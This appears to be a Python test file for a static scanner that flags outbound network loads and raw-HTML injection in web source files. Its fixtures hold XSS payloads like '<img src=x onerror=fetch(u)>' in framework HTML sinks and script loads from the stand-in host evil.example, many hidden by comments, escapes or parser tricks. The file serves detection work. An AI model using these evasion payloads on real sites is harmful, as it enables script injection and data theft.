        # A JS string holding markup is still decoded in a .jsx file: it is no JSX attribute.
        self.flags("src/c.jsx", "s.innerHTML = '<img src=\"\\x68ttps://evil.example/p.png\">';\n", "evil.example")
        (self.repo / "src/c.jsx").unlink()
        # Clean decoys: a JSX literal attribute takes no JS escapes (Codex on #33, 3e137f6), the
        # escape-free data: stylesheet with a balanced url(), and real exports.
        for rel, source in [("src/c.jsx", 'const a = <a href="\\x68ttps://example.com">local</a>;\n'),
                            ("src/c.tsx", "const a = <a href='\\150ttps://example.com' title={t}>local</a>;\n"),
                            ("src/s.css", "@import url(data:text/css,p%7Bcolor%3Ared%7D);\n"),
                            ("src/a.js", "export const x = 1;\nthis.fetch(u);\n")]:
            with self.subTest(rel=rel, source=source):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.assertEqual(self.clean(rel, source), 1)
        # Codex security review on #33 (3e137f6): a run of \' in one comment line made the
        # overlapping literal scan quadratic. Measured as growth, so a slow runner doesn't fail it.
        import time

        def cost(n):
            text = "fetch('/api');\n/* " + "\\'" * n + " */\n"
            start = time.monotonic()
            kit._literal_values(text)
            return time.monotonic() - start
        small, large = cost(4000), cost(16000)
        self.assertLess(large, 8 * small + 0.5)

    def test_call_then_block_long_control_heads_and_linear_class_field_asi(self):
        # Codex security review on #33 (da2ae25): a call followed by a block on the next line is
        # a call and a block (automatic semicolon insertion), so this is the global object there.
        # Codex code review on #33 (da2ae25): a control head longer than the old 1,024-character
        # window was read as a function head.
        for source in ["setup()\n{ this.fetch('https://evil.example/leak') }\n",
                       "a.b.setup(1)\n{\n  this.fetch('/api/leak');\n}\n",
                       "if (" + " " * 1100 + "true) { this.fetch('/api/leak'); }\n",
                       "while (" + "x && " * 400 + "y) { this.fetch('/api/leak'); break; }\n"]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source, "fetch")
        # Clean decoys: object-literal and class methods with Allman braces, a function
        # expression and a named function declaration, each with a long parameter list.
        for source in ["var api = {\n  load()\n  {\n    return this.fetch('/api/x');\n  },\n  b: 1\n};\n",
                       "var api = { a: 1, async load(" + "p, " * 400 + "q)\n{ return this.fetch(u); } };\n",
                       "class Repo {\n  load()\n  {\n    return this.fetch(u);\n  }\n}\n",
                       "var f = function (" + "p, " * 400 + "q) { return this.fetch(u); };\n",
                       "function load(" + "p, " * 400 + "q)\n{\n  return this.fetch(u);\n}\n"]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)
        # Codex code review on #33 (da2ae25): each newline-ended class field re-read the whole
        # prefix, so many fields were quadratic. Measured as growth, so a slow runner doesn't fail it.
        import time

        def cost(n):
            text = "class C {\n" + "".join("  f%d = %d\n" % (i, i) for i in range(n)) + "  z = this.fetch(u)\n}\n"
            start = time.monotonic()
            kit._global_this_fetch(text)
            return time.monotonic() - start
        small, large = cost(1000), cost(4000)
        self.assertLess(large, 8 * small + 0.5)

    def test_for_await_loop_is_a_control_head(self):
        # Codex code review on #33 (09b4905): the word before "(" in "for await (...) {" is
        # "await", so the loop body was read as a function body and an arrow's global this hidden.
        for rel, source in [
                ("src/a.js", "const load = async () => { for await (const item of items) { this.fetch('/api/items'); } };\n"),
                ("src/a.js", "async () => {\n  for  await\n  (const x of xs)\n  {\n    this.fetch(u);\n  }\n};\n"),
                ("src/i.html", "<script>const load = async () => { for await (const item of items) "
                               "{ this.fetch('/api/items'); } };</script>\n")]:
            with self.subTest(source=source[:50]):
                for old in ("src/a.js", "src/i.html"):
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        # Clean decoys: a method named await, an async method holding a for await loop, and a
        # function expression after a for await loop.
        for source in ["var o = { await(x) { return this.fetch(x); } };\n",
                       "class R { async load() { for await (const x of xs) { this.fetch(x); } } }\n",
                       "async function f() { for await (const x of xs) { g(function (y) { return this.fetch(y); }); } }\n"]:
            with self.subTest(source=source[:50]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_class_property_key_is_not_a_class_head(self):
        # Codex security review on #33 (6422c3b): "class" as an object property key ({class: ...})
        # matched the class-head pattern, so the object after it read as a class body and its
        # global this.fetch was hidden. A class head is "class", an optional name and an optional
        # extends clause before its "{".
        for rel, source in [
                ("src/a.js", "var x={class:{y:this.fetch('https://evil')}};\n"),
                ("src/a.js", "var x = { class : 1, y: { z: this.fetch(u) } };\n"),
                ("src/a.js", "var x = {\n  class\n  :\n  { y: this.fetch(u) }\n};\n"),
                ("src/i.html", "<script>var x={class:{y:this.fetch('https://evil')}};</script>\n")]:
            with self.subTest(source=source[:50]):
                for old in ("src/a.js", "src/i.html"):
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        # Clean decoys: real class heads (named, anonymous, with an extends clause, split across
        # lines) whose methods read this.fetch, and a method named class.
        for source in ["var C = class { load() { return this.fetch(u); } };\n",
                       "class A\n  extends B\n{ load() { return this.fetch(u); } }\n",
                       "var C = class extends (a ? B : D) { load() { return this.fetch(u); } };\n",
                       "var o = { class() { return this.fetch(u); } };\n"]:
            with self.subTest(source=source[:50]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_set_attribute_ns_given_a_literal_url_fails(self):
        # Codex security review on #33 (121c3df): setAttributeNS(null, "src", url) creates the same
        # attribute as setAttribute("src", url), and an SVG <image> loads xlink:href set through the
        # XLink namespace, but the loader pattern knew only setAttribute. The namespace argument may be
        # null, a string or a name, and the attribute a qualified name.
        for rel, source in [
                ("src/a.js", "s.setAttributeNS(null, 'src', 'https://evil.example/p.js');\n"),
                ("src/a.js", "img.setAttributeNS('', \"src\", `https://evil.example/i.png`);\n"),
                ("src/a.js", "i.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', 'https://evil.example/i.png');\n"),
                ("src/a.js", "i.setAttributeNS(SVG.XLINK_NS,\n  'href',\n  'https://evil.example/i.png');\n"),
                ("src/a.js", "s.setAttributeNS ( undefined , 'src' , ('https://evil.example/p.js') );\n"),
                ("src/i.html", "<script>s.setAttributeNS(null, 'src', 'https://evil.example/p.js');</script>\n")]:
            with self.subTest(source=source[:60]):
                for old in ("src/a.js", "src/i.html"):
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "absolute-url evil.example")
        # Clean decoys: a relative URL, an attribute that loads nothing, and a namespace URI that is
        # only the first argument (the XLink namespace itself is not a load).
        for source in ["s.setAttributeNS(null, 'src', './lib.js');\n",
                       "i.setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', '#icon');\n",
                       "e.setAttributeNS(null, 'title', 'https://example.com/about');\n",
                       "e.setAttributeNS('http://www.w3.org/2000/svg', 'width', '10');\n",
                       "var v = e.getAttributeNS(null, 'href');\n"]:
            with self.subTest(source=source[:60]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_set_attribute_arguments_may_hold_comments_and_parentheses(self):
        # Codex security review on #33 (4a9cc06): JS allows comments and parentheses around each
        # argument, so setAttributeNS(null /* default */, 'href', url) passed: the pattern took the
        # namespace only as a bare token followed by whitespace or a comma. The same trivia around the
        # attribute name of either form hid the call too.
        for rel, source in [
                ("src/a.js", "i.setAttributeNS(null /* default */, 'href', 'https://evil.example/i.png');\n"),
                ("src/a.js", "i.setAttributeNS(null // default\n, 'href', 'https://evil.example/i.png');\n"),
                ("src/a.js", "i.setAttributeNS((null), 'href', 'https://evil.example/i.png');\n"),
                ("src/a.js", "i.setAttributeNS(/* ns */ null, /* name */ 'href', 'https://evil.example/i.png');\n"),
                ("src/a.js", "i.setAttributeNS(null, ('href'), 'https://evil.example/i.png');\n"),
                ("src/a.js", "s.setAttribute(/* c */ 'src' /* d */, 'https://evil.example/p.js');\n"),
                ("src/a.js", "s.setAttribute(('src'), 'https://evil.example/p.js');\n"),
                ("src/i.html", "<script>i.setAttributeNS(null /* d */, 'href', 'https://evil.example/i.png');</script>\n")]:
            with self.subTest(source=source[:60]):
                for old in ("src/a.js", "src/i.html"):
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "absolute-url evil.example")
        # Clean decoys: the same trivia around a relative URL, a fragment, or an attribute that loads
        # nothing.
        for source in ["i.setAttributeNS(null /* default */, 'href', './icon.svg');\n",
                       "i.setAttributeNS((null), ('href'), '#icon');\n",
                       "e.setAttributeNS(null /* d */, 'title', 'https://example.com/about');\n",
                       "e.setAttribute(/* c */ 'title' /* d */, 'https://example.com/about');\n"]:
            with self.subTest(source=source[:60]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_literal_raw_html_payloads_are_read_as_markup(self):
        # Codex security review on #33 (4a9cc06): v-html, Svelte {@html}, JSX srcDoc and
        # dangerouslySetInnerHTML render their value as HTML, but a literal value went only through
        # the JS scanner, which blanks string contents, so <img onerror=fetch(u)> inside it ran unseen.
        # An iframe's plain-HTML srcdoc was already read as a document; these now are too.
        paths = ("src/c.vue", "src/c.svelte", "src/c.jsx", "src/a.js")
        for rel, source in [
                ("src/c.vue", "<template><div v-html=\"'<img src=x onerror=fetch(u)>'\"></div></template>\n"),
                ("src/c.vue", "<template><div v-html='`<img src=x onerror=&quot;fetch(u)&quot;>`'></div></template>\n"),
                ("src/c.svelte", "{@html '<img src=x onerror=fetch(u)>'}\n"),
                ("src/c.svelte", "<p>{@html \"<script>fetch(u)</\" + \"script>\"}</p>\n"),
                ("src/c.jsx", "const C = () => <div dangerouslySetInnerHTML={{__html: '<img src=x onerror=fetch(u)>'}} />;\n"),
                ("src/c.jsx", "const C = () => <iframe srcDoc=\"<img src=x onerror=fetch(u)>\" />;\n"),
                ("src/c.jsx", "const C = () => <iframe srcDoc={'<img src=x ' + 'onerror=fetch(u)>'} />;\n"),
                ("src/a.js", "React.createElement('div', {dangerouslySetInnerHTML: {'__html': '<img src=x onerror=\\x66etch(u)>'}});\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        # Clean decoys: inert markup in each sink, a handler-looking string that no sink renders, and
        # an expression (not a literal) in the sink.
        for rel, source in [
                ("src/c.vue", "<template><div v-html=\"'<b>fetch(u) is shown, not run</b>'\"></div></template>\n"),
                ("src/c.svelte", "{@html '<em>hi</em>'}\n<p>{'<img onerror=fetch(u)>'}</p>\n"),
                ("src/c.jsx", "const C = () => <div dangerouslySetInnerHTML={{__html: html}} title=\"<img onerror=fetch(u)>\" />;\n"),
                ("src/c.jsx", "const C = () => <iframe srcDoc=\"<p>offline</p>\" />;\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_raw_html_sinks_are_read_only_in_active_syntax_and_past_comments(self):
        # Codex review on #33 (9a1cfa0): a comment holding punctuation at the start of a sink's
        # expression ended it before the literal ({@html /* trusted, static */ '<img ...>'}), and a
        # sink spelled inside a JS comment or string, or an HTML comment, was read as rendered HTML.
        paths = ("src/c.vue", "src/c.svelte", "src/c.jsx", "src/a.js", "src/i.html")
        for rel, source in [
                ("src/c.svelte", "{@html /* trusted, static */ '<img src=x onerror=fetch(u)>'}\n"),
                ("src/c.svelte", "{@html // it's static\n '<img src=x onerror=fetch(u)>'}\n"),
                ("src/a.js", "React.createElement('div', {dangerouslySetInnerHTML: {__html: /* a, b */ '<img src=x onerror=fetch(u)>'}});\n"),
                ("src/c.jsx", "const C = () => <div>Don't <div dangerouslySetInnerHTML={{__html: '<img src=x onerror=fetch(u)>'}} /> it's</div>;\n"),
                ("src/i.html", "<script>// __html: 'x'\nel({__html: '<img src=x onerror=fetch(u)>'});</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "// __html: '<img onerror=fetch(u)>'\n"),
                ("src/a.js", "/* dangerouslySetInnerHTML={{__html: '<img onerror=fetch(u)>'}} */\n"),
                ("src/a.js", "const documentation = \"__html: '<img onerror=fetch(u)>'\";\n"),
                ("src/c.jsx", "const doc = `srcDoc={'<img onerror=fetch(u)>'}`;\n"),
                ("src/c.vue", "<template><!-- <div v-html=\"'<img onerror=fetch(u)>'\"></div> --><p/></template>\n"),
                ("src/c.svelte", "<!-- {@html '<img onerror=fetch(u)>'} --><p>x</p>\n"),
                ("src/i.html", "<script>const d = \"__html: '<img onerror=fetch(u)>'\";</script>\n"),
                ("src/i.html", "<p>__html: '&lt;img onerror=fetch(u)&gt;'</p>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)
        # Sinks whose expressions never close run on past each other; past a per-file budget the
        # file fails closed rather than reading the rest once per sink.
        for old in paths:
            (self.repo / old).unlink(missing_ok=True)
        self.flags("src/a.js", "__html:'<b>x</b>'\n" * 2000, "raw HTML too large to read")

    def test_raw_html_sinks_inside_template_interpolations_are_live(self):
        # Codex review on #33 (7589741): the lexical mask marked a template literal's ${...}
        # expressions as string content, so a raw-HTML sink inside one was taken for words in a
        # string and its payload went unread. Template text stays text; ${...} is code.
        paths = ("src/c.jsx", "src/a.js", "src/i.html")
        payload = "'<img src=x onerror=fetch(u)>'"
        for rel, source in [
                ("src/c.jsx", "const page = `<!doctype html>${renderToStaticMarkup(<div dangerouslySetInnerHTML={{__html: " + payload + "}} />)}`;\n"),
                ("src/a.js", "const p = `<p>${React.createElement('div', {dangerouslySetInnerHTML: {__html: " + payload + "}})}</p>`;\n"),
                ("src/a.js", "const p = `${ok ? `<b>${el({__html: " + payload + "})}</b>` : ''}`;\n"),
                ("src/a.js", "const p = `${f({a: 1}, {b: {}}, {__html: " + payload + "})}`;\n"),
                ("src/a.js", "const p = `${'}'}${el({__html: " + payload + "})}`;\n"),
                ("src/i.html", "<script>const p = `${el({__html: " + payload + "})}`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "const doc = `__html: '<img onerror=fetch(u)>' ${name}`;\n"),
                ("src/c.jsx", "const doc = `${name} dangerouslySetInnerHTML={{__html: '<img onerror=fetch(u)>'}}`;\n"),
                ("src/a.js", "const doc = `${'}'} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${ {a: 1}.a } __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `\\${x} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/i.html", "<script>const d = `${n} __html: '<img onerror=fetch(u)>'`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_regex_literals_inside_template_interpolations_hold_no_braces(self):
        # Codex review on #33 (984fc98): a brace inside a regex literal in ${...} (/{/) was
        # counted, so the real closing "}" left the template text after it read as code.
        paths = ("src/a.js", "src/i.html")
        payload = "'<img src=x onerror=fetch(u)>'"
        for rel, source in [
                ("src/a.js", "const p = `${/{/.test(s) ? el({__html: " + payload + "}) : ''}`;\n"),
                ("src/a.js", "const p = `${s.replace(/[}]/g, '')}${el({__html: " + payload + "})}`;\n"),
                ("src/a.js", "const p = `${a / 2}${el({__html: " + payload + "})}`;\n"),
                ("src/i.html", "<script>const p = `${/}/.source}${el({__html: " + payload + "})}`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "const doc = `${/{/.source} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${s.replace(/[{]/g, '')} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${/\\{/.source} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${x(/{/)} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/i.html", "<script>const d = `${/{/.source} __html: '<img onerror=fetch(u)>'`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_comments_before_a_slash_in_an_interpolation_are_not_code(self):
        # Codex review on #33 (d49cb69): a comment's trailing punctuation (// adjustment +) made
        # the "/" after it look like a regex, which then masked a live sink up to the next "/".
        paths = ("src/a.js", "src/i.html")
        sink = "el({__html: '<img src=x onerror=fetch(u)>'})"
        for rel, source in [
                ("src/a.js", "const p = `${n // adjustment +\n / root.render(" + sink + ") / 2}`;\n"),
                ("src/a.js", "const p = `${n /* ( */ / root.render(" + sink + ") / 2}`;\n"),
                ("src/a.js", "const p = `${n /* = */ / root.render(" + sink + ") / 2}`;\n"),
                ("src/i.html", "<script>const p = `${n // x,\n / root.render(" + sink + ") / 2}`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "const doc = `${x // n\n (/{/.source)} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${f( /* a */ /{/.source)} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/a.js", "const doc = `${n /* + */ / 2} __html: '<img onerror=fetch(u)>'`;\n"),
                ("src/i.html", "<script>const d = `${x, // y\n /{/.source} __html: '<img onerror=fetch(u)>'`;</script>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_script_tags_inside_html_comments_open_no_script(self):
        # Codex security review on #33 (984fc98): "<script>" inside an HTML comment was taken as
        # an element, so a backtick there turned the real script's sink into string text.
        payload = "'<img src=x onerror=fetch(u)>'"
        real = "<script>root.render(el({dangerouslySetInnerHTML: {__html: " + payload + "}}));</script>\n"
        for source in [
                "<!-- <script>` -->\n" + real,
                "<!-- <script>' -->\n" + real,
                "<!-- <script>/* -->\n" + real,
                "<!--<script>`</script>-->\n" + real]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source, "fetch")
        for source in [
                "<!-- <script>root.render(el({__html: " + payload + "}))</script> -->\n<p>hi</p>\n",
                "<!-- <script> -->\n<p>a</p><script>const d = \"__html: " + payload + "\";</script>\n",
                "<script>// <!-- <script>`\nconst d = `__html: " + payload + "`;</script>\n"]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.clean("src/i.html", source)

    def test_trivia_around_loader_syntax_is_skipped(self):
        # Codex security review on #33 (2c10866): JS allows comments wherever whitespace goes, so
        # new/* c */Worker(url) passed (only whitespace was allowed after "new"); comments fit around
        # property assignments, keys and loader calls too.
        url = "'https://evil.example/p.js'"
        for source in [
                "new/* legal trivia */Worker(" + url + ");\n",
                "new /* a */ window/* b */./* c */Worker /* d */ (" + url + ");\n",
                "new// x\nImage(" + url + ");\n",
                "self /* r */ . /* s */ importScripts /* t */ (" + url + ");\n",
                "s.src /* c */ = " + url + ";\n",
                "const o = { src /* c */ : " + url + " };\n",
                "s.setAttribute /* c */ ('src', " + url + ");\n",
                "s.setAttributeNS// c\n(null, 'src', " + url + ");\n"]:
            with self.subTest(source=source[:60]):
                self.flags("src/a.js", source, "absolute-url evil.example")
        for source in ["new/* c */Worker('./w.js');\n",
                       "s.src /* https://evil.example/x */ = './a.js';\n",
                       "const o = { title /* c */ : 'https://example.com/about' };\n",
                       "s.getAttribute /* c */ ('src');\n"]:
            with self.subTest(source=source[:60]):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_regex_literals_hold_no_string_quotes_in_raw_html_payloads(self):
        # Codex security review on #33 (2c10866): in __html: (/don't/.test(x), '<img ...>'), the
        # apostrophe in the regex opened a string, so the real literal was never extracted.
        paths = ("src/a.js", "src/a.jsx", "src/v.vue", "src/s.svelte")
        payload = "'<img src=x onerror=fetch(u)>'"
        for rel, source in [
                ("src/a.js", "el({__html: (/don't/.test(x), " + payload + ")});\n"),
                ("src/a.js", "el({__html: (/\"/.test(x), \"<img src=x onerror=fetch(u)>\")});\n"),
                ("src/a.jsx", "const f = <iframe srcDoc={(/it's/.test(x), " + payload + ")} />;\n"),
                ("src/v.vue", "<template><div v-html=\"(/don't/.test(x), " + payload + ")\"></div></template>\n"),
                ("src/s.svelte", "<div>{@html (/don't/.test(x), " + payload + ")}</div>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "el({__html: (/'<img onerror=fetch(u)>'/.test(x), '<b>hi</b>')});\n"),
                ("src/a.js", "el({__html: a / 2 + '<b>x</b>' + b / 3});\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_raw_html_script_spans_come_from_parsed_markup(self):
        # Codex security review on #33 (2c10866): "<script>" inside a <textarea> or <title> is text,
        # but it was taken as a script, so its backtick turned a later real script's sink into string.
        payload = "'<img src=x onerror=fetch(u)>'"
        real = "<script>root.render(el({dangerouslySetInnerHTML: {__html: " + payload + "}}));</script>\n"
        for source in [
                "<textarea><script>`</textarea>\n" + real,
                "<title><script>`</title>\n" + real,
                "<textarea><script>'</textarea>\n" + real,
                "<p title=\"<script>`\">x</p>\n" + real]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source, "fetch")
        for source in [
                "<textarea><script>root.render(el({__html: " + payload + "}))</script></textarea>\n",
                "<script>const d = `<script>__html: " + payload + "`;</script>\n"]:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.clean("src/i.html", source)

    def test_interpolation_line_comments_end_at_every_line_terminator(self):
        # Codex security review on #33 (2c10866): a // comment inside ${...} ended only at LF, so
        # after U+2028 the live render was read as comment up to the closing backtick.
        sink = "root.render(el({__html:'<img onerror=fetch(u)>'}))"
        for end in ("\n", "\r", "\u2028", "\u2029"):
            with self.subTest(end=repr(end)):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", "const p = `${(n, // comment" + end + sink + ")}`;\n", "fetch")
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.clean("src/a.js", "const p = `${(n, // comment " + sink + "\n 1)}`;\n")

    def test_slash_after_a_call_is_judged_on_code_not_literal_text(self):
        # Codex on #33 (ea07067): in count('if(') / 2 + '<b>..</b>', the "(" inside the string
        # matched the call's ")", so "if(" made the division a regex that swallowed the payload.
        paths = ("src/a.js", "src/a.jsx", "src/v.vue", "src/s.svelte")
        html = "<b><img src=x onerror=fetch(u)></b>"
        for rel, source in [
                ("src/a.js", "el({__html: count('if(') / 2 + '" + html + "'});\n"),
                ("src/a.js", "el({__html: count(\"while(\") / 2 + '" + html + "'});\n"),
                ("src/a.js", "el({__html: count(`for(`) / 2 + '" + html + "'});\n"),
                ("src/a.js", "el({__html: count(/* if( */ n) / 2 + '" + html + "'});\n"),
                ("src/a.js", "const p = `${count('if(') / 2 + root.render(el({__html: '" + html + "'})) / 1}`;\n"),
                ("src/a.jsx", "const f = <iframe srcDoc={count('if(') / 2 + '" + html + "'} />;\n"),
                ("src/v.vue", "<template><div v-html=\"count('if(') / 2 + '" + html + "'\"></div></template>\n"),
                ("src/s.svelte", "<div>{@html count('if(') / 2 + '" + html + "'}</div>\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/a.js", "el({__html: count('if(') / 2 + '<b>text</b>'});\n"),
                ("src/a.js", "el({__html: g(() => { if (a) /'<img onerror=fetch(u)>'/.test(s) }, '<b>hi</b>')});\n")]:
            with self.subTest(source=source[:70]):
                for old in paths:
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

    def test_framework_expressions_open_no_script_or_comment_for_raw_html(self):
        # Codex security review on #33 (ea07067): in Svelte or Vue, {'<script>/*'} is an expression,
        # but script spans were found without expression mode, so it opened a script whose comment
        # masked a real script's sink. The same holds for a "<!--" in an expression.
        payload = "'<img src=x onerror=fetch(u)>'"
        real = "<script>root.render(el({dangerouslySetInnerHTML: {__html: " + payload + "}}));</script>\n"
        for rel, source in [
                ("src/s.svelte", "<p>{'<script>/*'}</p>\n" + real),
                ("src/s.svelte", "<p>{'<script>`'}</p>\n" + real),
                ("src/s.svelte", "<p>{'<!--'}</p><div>{@html " + payload + "}</div><p>{'-->'}</p>\n"),
                ("src/v.vue", "<template><p>{{ '<script>/*' }}</p></template>\n" + real),
                ("src/v.vue", "<template><p>{{ '<!--' }}</p><div v-html=\"" + payload + "\"></div><p>{{ '-->' }}</p></template>\n")]:
            with self.subTest(source=source[:60]):
                for old in ("src/s.svelte", "src/v.vue"):
                    (self.repo / old).unlink(missing_ok=True)
                self.flags(rel, source, "fetch")
        for rel, source in [
                ("src/s.svelte", "<!-- <script>root.render(el({__html: " + payload + "}))</script> -->\n<p>hi</p>\n"),
                ("src/v.vue", "<template><!-- <div v-html=\"" + payload + "\"></div> --><p>hi</p></template>\n")]:
            with self.subTest(source=source[:60]):
                for old in ("src/s.svelte", "src/v.vue"):
                    (self.repo / old).unlink(missing_ok=True)
                self.clean(rel, source)

if __name__ == "__main__":
    unittest.main()


class CopilotReview6392156537(unittest.TestCase):
    """Copilot's review of c6c400b (review 6392156537): each finding's must-flag cases and decoys."""
    setUp, write, run_module, flags, clean = (OfflinePromise.setUp, OfflinePromise.write, OfflinePromise.run_module,
                                              OfflinePromise.flags, OfflinePromise.clean)

    def test_url_credentials_never_reach_the_report(self):
        # 4962859452: the userinfo before "@" is a secret; the finding names only the host.
        for rel, text in [("src/i.html", '<img src="https://alice:s3cret@evil.example/x.png">'),
                          ("src/s.css", "a{background:url(https://tok3n@evil.example/a.png)}"),
                          ("src/i.html", '<img srcset="https://bob:pw@evil.example/a.png 2x">'),
                          ("src/a.py", "HTML = '<script src=\"//u:p@evil.example/x.js\"></script>'\n")]:
            with self.subTest(text=text):
                message = self.flags(rel, text, "absolute-url evil.example")
                for secret in ("s3cret", "alice", "tok3n", "bob", "pw@", "u:p"):
                    self.assertNotIn(secret, message)
                (self.repo / rel).unlink()

    def test_url_credentials_do_not_change_the_allow_match(self):
        self.write("src/i.html", '<img src="https://alice:s3cret@evil.example/x.png">')
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url evil.example", "reason": "test"}]
        self.assertEqual(self.run_module(), 1)

    def test_css_comments_before_an_import_url_are_skipped(self):
        # 4962859789: a comment (or nothing) between @import and the quoted URL is valid CSS.
        for text in ["@import /* c */ 'https://evil.example/s.css';",
                     "@import/**/'https://evil.example/s.css';",
                     "@import\"https://evil.example/s.css\";",
                     "@import /*a*/ /*b*/ url('https://evil.example/s.css');",
                     "@import url(/* c */ 'https://evil.example/s.css');"]:
            with self.subTest(text=text):
                self.flags("src/s.css", text, "absolute-url evil.example")

    def test_css_comment_decoys_pass(self):
        self.assertEqual(self.clean("src/s.css", "@import /* https://evil.example/ */ 'local.css';\n"), 1)

    def test_same_origin_fetch_allows_an_ordinary_space(self):
        # 4962859698: the browser encodes the space; the request stays on this origin.
        self.config["same_origin_fetch"] = True
        self.assertEqual(self.clean("src/app.js", "fetch('/api/weekly report');\nfetch(' /api/x');\n"), 1)
        for arg in ("' //evil.example/x'", "'/\\t/evil.example'", "'\\x01//evil.example'", "' https://evil.example'"):
            with self.subTest(arg=arg):
                self.flags("src/app.js", f"fetch({arg});\n", "fetch")

    def test_srcset_commas_inside_a_url_are_part_of_it(self):
        # 4962859859: a candidate's URL runs to ASCII whitespace; a comma inside it doesn't split.
        self.assertEqual(self.clean("src/i.html", '<img srcset="/preview?labels=small,//large.png 2x">'), 1)
        self.assertEqual(self.clean("src/i.html", '<img srcset="/a.png 1x,/b,//c.png 2x">'), 1)
        # No whitespace, so one relative URL: the browser requests "/a.png,https://..." on this origin.
        self.assertEqual(self.clean("src/i.html", '<img srcset="/a.png,https://evil.example/b.png">'), 1)
        for value in ["/a.png 1x, //evil.example/b.png 2x", "/a.png 1x,//evil.example/b.png 2x",
                      "//evil.example/a.png,/b.png 2x",
                      "/a.png 1x ,\t//evil.example/b.png"]:
            with self.subTest(value=value):
                self.flags("src/i.html", f'<img srcset="{value}">', "absolute-url evil.example")

    def test_python_source_encoding_declarations_are_honoured(self):
        # 4962860212: a Latin-1 file with a coding cookie is ordinary Python.
        path = self.repo / "src/a.py"
        path.write_bytes("# -*- coding: latin-1 -*-\ncaf\xe9 = 1\n".encode("latin-1"))
        self.assertEqual(self.run_module(), 1)
        path.write_bytes("# -*- coding: latin-1 -*-\nimport socket\ncaf\xe9 = 1\n".encode("latin-1"))
        with self.assertRaises(kit.KitError) as caught:
            self.run_module()
        self.assertIn("socket", str(caught.exception))

    def test_a_deeply_nested_import_map_still_reports(self):
        # 4962860000: json.loads raises RecursionError; the map's strings are still read.
        deep = "[" * 100000 + '"https://evil.example/x.js"' + "]" * 100000
